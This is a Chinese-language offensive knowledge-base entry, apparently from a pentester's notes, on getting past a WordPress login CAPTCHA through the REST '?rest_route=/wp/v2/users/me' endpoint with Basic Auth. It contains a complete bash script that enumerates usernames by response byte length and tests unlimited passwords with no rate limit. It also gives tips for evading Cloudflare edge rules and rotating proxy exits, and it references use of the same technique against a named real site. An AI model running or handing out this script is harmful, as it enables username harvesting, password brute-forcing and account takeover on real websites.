# WordPress /?rest_route=/wp/v2/users/me —— Basic Auth 绕过 wp-login Turnstile 的三态用户名枚举 / 无限口令校验

## 适用前提
- 目标为 WordPress，wp-login.php / 注册 / lostpassword 侧部署了 Cloudflare Turnstile（或其它图形码），无 token 必被拒
- REST 的 `/wp/v2/users/me` 走 HTTP Basic Auth（application password 认证链），该链不在 wp-login 的前置校验内
- 零 Cookie、零 Nonce、无需任何账号
- ⚠ 前置 Cloudflare 时先验路径形态（见下），否则会被 520 误导成「路由不存在」

## ★ 路径形态（本类目标最容易踩的坑）
```bash
T=https://<target>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# 主路径：Cloudflare 可能对 /wp-json/ 前缀统一回 520（16B text/plain，带 cf-ray）
curl -sk -m 30 -A "$UA" "$T/wp-json/wp/v2/users/me" -w '\n[%{http_code} %{size_download}]\n'
# → HTTP 520 / 16B  "error code: 520"
#   判据：无凭据与「不存在用户」两类请求同为 520 ⇒ 与应用层凭据状态无关，是边缘前缀规则

# 替代形态：落到 index.php?rest_route=，绕过 /wp-json/ 前缀的边缘规则
curl -sk -m 30 -A "$UA" "$T/?rest_route=/wp/v2/users/me" -w '\n[%{http_code} %{size_download}]\n'
# → HTTP 401 / 98B  rest_forbidden（真正的应用层响应）
```
`$T/index.php?rest_route=/wp/v2/users/me` 与 `?rest_route=` 同效。

## 三态判据（字节长度即可二分；均为 application/json + cf-cache-status: DYNAMIC）
| 状态 | 请求 | HTTP | 字节 | JSON code |
|---|---|---|---|---|
| 无凭据基线 | 不带 Authorization | 401 | 98 | `rest_forbidden` |
| 用户不存在 | `-u 'zzz_nouser_<rand>:x'` | 401 | 143 | `invalid_username` |
| 用户存在·口令错 | `-u '<user>:<wrongpass>'` | 401 | 121 | `incorrect_password` |
| 用户存在·空口令 | `-u '<user>:'` | 401 | 98 | `rest_forbidden`（第二阴性对照） |
| 口令正确 | `-u '<user>:<rightpass>'` | 200 | — | 返回用户对象 = 账号接管 |

响应体原文（可直接按长度 grep 判读）：
```
# 98B
{"code":"rest_forbidden","message":"Sorry, you are not allowed to do that.","data":{"status":401}}
# 143B
{"code":"invalid_username","message":"<strong>Error:</strong> Unknown username. Check again or try your email address.","data":{"status":401}}
# 121B
{"code":"incorrect_password","message":"The provided password is an invalid application password.","data":{"status":401}}
```

## 完整复现脚本
```bash
#!/usr/bin/env bash
# 用法：bash wp_rest_route_basic_auth_enum.sh https://<target> [username ...]
set -u
T="${1:?usage: $0 https://<target> [username ...]}"; shift || true
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
U="$T/?rest_route=/wp/v2/users/me"

echo '[0] 形态对照'
curl -sk -m 30 -A "$UA" "$T/wp-json/wp/v2/users/me" -o /dev/null -w '  wp-json            HTTP=%{http_code} BYTES=%{size_download}\n'
curl -sk -m 30 -A "$UA" "$U"                          -o /dev/null -w '  ?rest_route=       HTTP=%{http_code} BYTES=%{size_download}\n'

echo '[1] 阴性对照：不存在的 REST 路由（应为 404 / 0B / text/html）'
curl -sk -m 30 -A "$UA" "$T/?rest_route=/wp/v2/zzznotexist" -o /dev/null -w '  nonexist-route    HTTP=%{http_code} BYTES=%{size_download}\n'

echo '[2] 阴性基线：随机不存在用户（应为 401 / 143B invalid_username）'
curl -sk -m 30 -A "$UA" -u "zzz_nouser_$RANDOM:x" "$U" -o /dev/null -w '  rand-user         HTTP=%{http_code} BYTES=%{size_download}\n'

echo '[3] 候选用户名枚举（121B=存在 / 143B=不存在）'
LIST="${*:-admin support administrator info sales buycard test root wordpress shop manager editor}"
for u in $LIST; do
  R=$(curl -sk -m 30 -A "$UA" -u "$u:WrongPass!2024" "$U" -w '|%{http_code}|%{size_download}' -o /tmp/b.$$)
  printf '  %-24s %s  %s\n' "$u" "$R" "$(head -c 90 /tmp/b.$$)"
  rm -f /tmp/b.$$
  sleep 1
done

echo '[4] 无速率限制自证：同一账号 8 次错口令（应 8/8 = 401/121B，无 429）'
for i in $(seq 1 8); do
  curl -sk -m 30 -A "$UA" -u "admin:burst${i}!Xq" "$U" -o /dev/null -D /tmp/h.$$ \
       -w "  #$i  HTTP=%{http_code} BYTES=%{size_download}\n"
  grep -iE '^(HTTP/|retry-after:)|cf-mitigated' /tmp/h.$$ | sed 's/^/      /'
  rm -f /tmp/h.$$
  sleep 1
done
```

## 阴性对照（必做，排除 CDN 伪造响应）
```bash
curl -sk -A "$UA" "$T/?rest_route=/wp/v2/zzznotexist" -w '\n[%{http_code} %{size_download}]\n'
# → 404 / 0B / text/html（nginx 空 404，与应用层 401 JSON 形态截然不同）
```

## 无速率限制实证
对同一已存在用户以 1s 间隔连发 8 次不同错口令 → 8/8 全部 401/121B `incorrect_password`，响应头无 429 / 无 Retry-After / 无 cf-mitigated / 无验证码质询页；连打后立即复测仍 401/121B（账号未锁定）。累计 25 次失败零惩罚。

## 常见失败原因
- **只打 /wp-json/ 形态就判「路由不存在」**：CF 520 与应用层无关，必须再试 `?rest_route=`；这是本族最主要的误判来源
- 走代理被 CF 挑战页污染：先看响应体是否为 `<title>Just a moment...</title>`。注意反向情况也存在——有的站直连出口被全站 403 拉黑，反而必须走代理池出口；两种出口各打一发再定
- **只发一次就下结论**：存在性 oracle 必须配阳性（已知存在账号）+ 阴性（随机不存在账号）双基线，并各复测 2 次确认字节一致
- 单次 403 / 大 HTML 不要当结论：CF 边缘抖动会让个别请求返回 403/5662B HTML，同口令立即重放即回 401/121B；同口令换不存在用户名走 143B 分支可反证「403 与正在校验口令无关」
- 把 98B `rest_forbidden`（空口令）误判为「用户不存在」：空口令走的是另一分支，不是 invalid_username

## 影响
把「有 CAPTCHA 的口令校验面」降级为「零防护、无速率限制、无锁定的无限次在线口令校验面」，同时提供用户名/邮箱枚举。拿到任一有效口令即等于账号接管（REST 会返回用户对象）。

## 未闭环的部分（不要越级主张）
即便三态成立，`/wp/v2/users/me/application-passwords`、`/wp/v2/settings`、`/wp/v2/users` 在无真实口令时返回的仍是同一条 121B `incorrect_password`（共用同一条 authenticate 链）。所以「能校验」≠「已接管」，未命中口令前只能主张「无限枚举 + 无限校验通道」。

## 关联
- kb#869（giftcardinstant.com 同技法）：那条 `/wp-json/` 主路径可达，三态是 `rest_not_logged_in` / `invalid_username` / `incorrect_password` / `invalid_email`。本条新增的是 **`/wp-json/` 被 CF 520 时的 `?rest_route=` 形态判据** 与 **98/143/121 字节级三态基线**。